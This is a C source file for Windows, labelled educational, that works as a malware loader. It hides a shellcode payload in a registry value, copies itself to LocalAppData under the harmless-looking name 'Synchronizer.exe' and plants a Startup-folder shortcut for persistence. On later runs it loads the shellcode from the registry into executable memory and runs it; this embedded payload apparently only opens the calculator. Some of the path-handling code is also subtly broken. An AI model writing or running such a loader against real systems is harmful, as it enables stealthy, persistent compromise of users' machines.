/*
 * Disclaimer:
 * This code was created for educational purposes only.
 * The author does not take responsibility for any misuse 
 * or unintended consequences arising from its application.
 * Users are encouraged to exercise caution and adhere to 
 * all relevant laws and regulations when utilizing this code.
 */

#include <Windows.h>
#include <shlobj.h>
#include <stdio.h>
#include <Shlwapi.h>
#include <knownfolders.h>
#include <wchar.h>

#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "Shell32.lib")

#define SUBKEY L"Synchronize"
#define VALUE L"SyncTime"
#define NEWFILENAME L"Synchronizer.exe"
#define LNKFILENAME L"Synchronizer.lnk"

BOOL CopySelf(LPCWSTR TargetDirectory) {

	wchar_t currPath[MAX_PATH];
	wchar_t targetPath[MAX_PATH];

	DWORD PathLength = GetModuleFileNameW(NULL, currPath, MAX_PATH);
	if (PathLength == 0 || PathLength > MAX_PATH) {
		printf("Error getting current path length.\n");
		return FALSE;
	}

	wcscpy_s(targetPath, MAX_PATH, TargetDirectory);

	BOOL bAppend = PathAppendW(TargetDirectory, NEWFILENAME);
	if (!bAppend) {
		printf("Error concatenating path: %lu\n", GetLastError());
		return FALSE;
	}
	
	BOOL copyFile = CopyFileW(currPath, targetPath, FALSE);
	if (!copyFile) {
		printf("Error copying file: %d\n", GetLastError());
		return FALSE;
	}

	return TRUE;
}

BOOL CreateLnk(LPCWSTR szTargetPath, LPCWSTR szLnkPath) {
	HRESULT hr;
	IShellLink* pShellLink = NULL;
	IPersistFile* pPersistFile = NULL;

	BOOL bAppend = PathAppendW(szTargetPath, NEWFILENAME);
	if (!bAppend) {
		printf("Error concatenating path: %lu\n", GetLastError());
		return FALSE;
	}

	hr = CoInitialize(NULL);
	if (FAILED(hr)) {
		printf("CoCreateInstance failed: 0x%lx\n", hr);
		return FALSE;
	}
	hr = CoCreateInstance(&CLSID_ShellLink, NULL, CLSCTX_INPROC_SERVER, &IID_IShellLink, (LPVOID*)&pShellLink);

	hr = pShellLink->lpVtbl->SetPath(pShellLink, szTargetPath);
	if (hr != S_OK) {
		printf("Error in CoCreateInstance: %ld.\n", GetLastError());
		return FALSE;
	}
	hr = pShellLink->lpVtbl->SetWorkingDirectory(pShellLink, szTargetPath);
	hr = pShellLink->lpVtbl->QueryInterface(pShellLink, &IID_IPersistFile, (LPVOID*)&pPersistFile);
	hr = pPersistFile->lpVtbl->Save(pPersistFile, szLnkPath, TRUE);

	pPersistFile->lpVtbl->Release(pPersistFile);
	pShellLink->lpVtbl->Release(pShellLink);
	CoUninitialize();

	return TRUE;
}


const UCHAR pload[] = {
	"\x48\x31\xff\x48\xf7\xe7\x65\x48\x8b\x58\x60\x48\x8b\x5b\x18\x48"
	"\x8b\x5b\x20\x48\x8b\x1b\x48\x8b\x1b\x48\x8b\x5b\x20\x49\x89\xd8"
	"\x8b\x5b\x3c\x4c\x01\xc3\x48\x31\xc9\x66\x81\xc1\xff\x88\x48\xc1"
	"\xe9\x08\x8b\x14\x0b\x4c\x01\xc2\x4d\x31\xd2\x44\x8b\x52\x1c\x4d"
	"\x01\xc2\x4d\x31\xdb\x44\x8b\x5a\x20\x4d\x01\xc3\x4d\x31\xe4\x44"
	"\x8b\x62\x24\x4d\x01\xc4\xeb\x32\x5b\x59\x48\x31\xc0\x48\x89\xe2"
	"\x51\x48\x8b\x0c\x24\x48\x31\xff\x41\x8b\x3c\x83\x4c\x01\xc7\x48"
	"\x89\xd6\xf3\xa6\x74\x05\x48\xff\xc0\xeb\xe6\x59\x66\x41\x8b\x04"
	"\x44\x41\x8b\x04\x82\x4c\x01\xc0\x53\xc3\x48\x31\xc9\x80\xc1\x07"
	"\x48\xb8\x0f\xa8\x96\x91\xba\x87\x9a\x9c\x48\xf7\xd0\x48\xc1\xe8"
	"\x08\x50\x51\xe8\xb0\xff\xff\xff\x49\x89\xc6\x48\x31\xc9\x48\xf7"
	"\xe1\x50\x48\xb8\x9c\x9e\x93\x9c\xd1\x9a\x87\x9a\x48\xf7\xd0\x50"
	"\x48\x89\xe1\x48\xff\xc2\x48\x83\xec\x20\x41\xff\xd6"
};


int main() {

	DWORD bytesRead = 0;

	LSTATUS FindPayload = RegGetValueW(HKEY_CURRENT_USER, SUBKEY, VALUE, RRF_RT_ANY, NULL, NULL, &bytesRead);
	if (FindPayload != ERROR_SUCCESS) {
		printf("[x] Payload not found in the registry.\n");
		printf("[i] Writing payload to the registry and setting persistence...\n");
		printf("<Enter> to continue...");
		getchar();


		// If the sc does not exist in the registry, store it in registry

		HKEY hSubKey = NULL;
		DWORD dwDisposition = 0;
		LSTATUS CreateKey = RegCreateKeyExW(HKEY_CURRENT_USER, SUBKEY, 0, NULL, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &hSubKey, &dwDisposition);
		if (CreateKey != ERROR_SUCCESS) {
			printf("Error creating the key: %d\n", GetLastError());
			return 1;
		}
		LSTATUS SetValue = RegSetKeyValue(HKEY_CURRENT_USER, SUBKEY, VALUE, REG_BINARY, &pload, sizeof(pload));
		if (SetValue != ERROR_SUCCESS) {
			printf("Error setting the value.\n");
			return 1;
		}

		if (hSubKey)
			RegCloseKey(hSubKey);

		// Copy itself for persistent execution

		wchar_t localAppData[MAX_PATH];
		DWORD appDataLen = GetEnvironmentVariableW(L"LOCALAPPDATA", localAppData, MAX_PATH);
		if (appDataLen == 0 || appDataLen > MAX_PATH) {
			printf("Error getting AppData path length.\n");
			return 1;
		}

		wchar_t localAppDataNoFile[MAX_PATH];
		wcscpy_s(localAppDataNoFile, MAX_PATH, localAppData);

		BOOL target_path = PathAppendW(localAppData, NEWFILENAME);
		if (!target_path) {
			printf("Error concatenating path: %d\n", GetLastError());
			return FALSE;
		}
		printf("Synchronize.exe will be saved to: %ls\n", localAppData);

		CopySelf(localAppData);

		// Create persistence

		PWSTR pStartup = NULL;
		SHGetKnownFolderPath(&FOLDERID_Startup, 0, NULL, &pStartup);
		wchar_t persistPath[MAX_PATH];
		wcscpy_s(persistPath, MAX_PATH, pStartup);
		CoTaskMemFree(pStartup);
		PathAppendW(persistPath, LNKFILENAME);

		CreateLnk(localAppDataNoFile, persistPath);

		return 0;

		// Self Delete if not running from persistent path - not implemented yet
		//wchar_t currentPath[MAX_PATH];
		//DWORD dwPathLen = GetModuleFileNameW(NULL, currentPath, MAX_PATH);
	}
	else {

		DWORD bytesRead = 0;
		LSTATUS status = RegGetValueW(HKEY_CURRENT_USER, SUBKEY, VALUE,
			RRF_RT_REG_BINARY, NULL, NULL, &bytesRead);

		if (status != ERROR_SUCCESS || bytesRead == 0) {
			printf("[!] Failed to get registry value size: %d\n", GetLastError());
			return 1;
		}

		PVOID pBytes = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bytesRead);
		if (pBytes == NULL) {
			printf("[!] HeapAlloc Failed With Error : %d\n", GetLastError());
			return 1;
		}


		status = RegGetValueW(HKEY_CURRENT_USER, SUBKEY, VALUE, RRF_RT_REG_BINARY, NULL, pBytes, &bytesRead);
		if (status != ERROR_SUCCESS) {
			printf("[!] RegGetValueW Failed: %d\n", status);
			HeapFree(GetProcessHeap(), 0, pBytes);
			return 1;
		}


		DWORD dwOldProtect = 0;
		if (!VirtualProtect(pBytes, bytesRead, PAGE_EXECUTE_READWRITE, &dwOldProtect)) {
			printf("[!] VirtualProtect Failed: %d\n", GetLastError());
			HeapFree(GetProcessHeap(), 0, pBytes);
			return 1;
		}

		((void(*)())pBytes)();

		VirtualProtect(pBytes, bytesRead, dwOldProtect, &dwOldProtect);
		HeapFree(GetProcessHeap(), 0, pBytes);

		return 0;
	}

	return 0;
}
